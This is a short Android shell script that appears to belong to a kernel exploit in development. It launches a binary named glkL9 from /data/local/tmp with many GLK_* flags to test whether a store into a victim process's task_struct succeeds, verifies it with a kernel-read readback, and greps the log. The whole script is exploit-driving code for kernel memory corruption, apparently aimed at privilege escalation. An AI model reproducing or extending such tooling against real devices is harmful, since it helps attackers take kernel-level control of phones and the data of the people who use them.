#!/system/bin/sh
# Does a store into the victim's task_struct execute?  Check with a kread readback.
#   $1 = tag
cd /data/local/tmp || exit 1
TAG=${1:-w1}
LOG=/data/local/tmp/wt_$TAG.log
env GLK_L5=1 GLK_TASK_WTEST=1 GLK_SIGKICK=1 GLK_SHIFT=4 \
    GLK_CLEAN=1 GLK_OWNER_ZERO=1 GLK_RELEASE_PIPE=1 GLK_FAKE_TOP=1 \
    GLK_ONE_CALL=1 GLK_NO_FALLBACK=1 GLK_TASK_OWNER=1 GLK_ONE_SHOT=1 \
    GLK_ARM_CHILD=1 \
    timeout 400 ./glkL9 --load-prebuilt-profile ./profile.bin > "$LOG" 2>&1
echo "rc=$?"
grep -E 'child_pid|L5 wtest' "$LOG" | tail -6
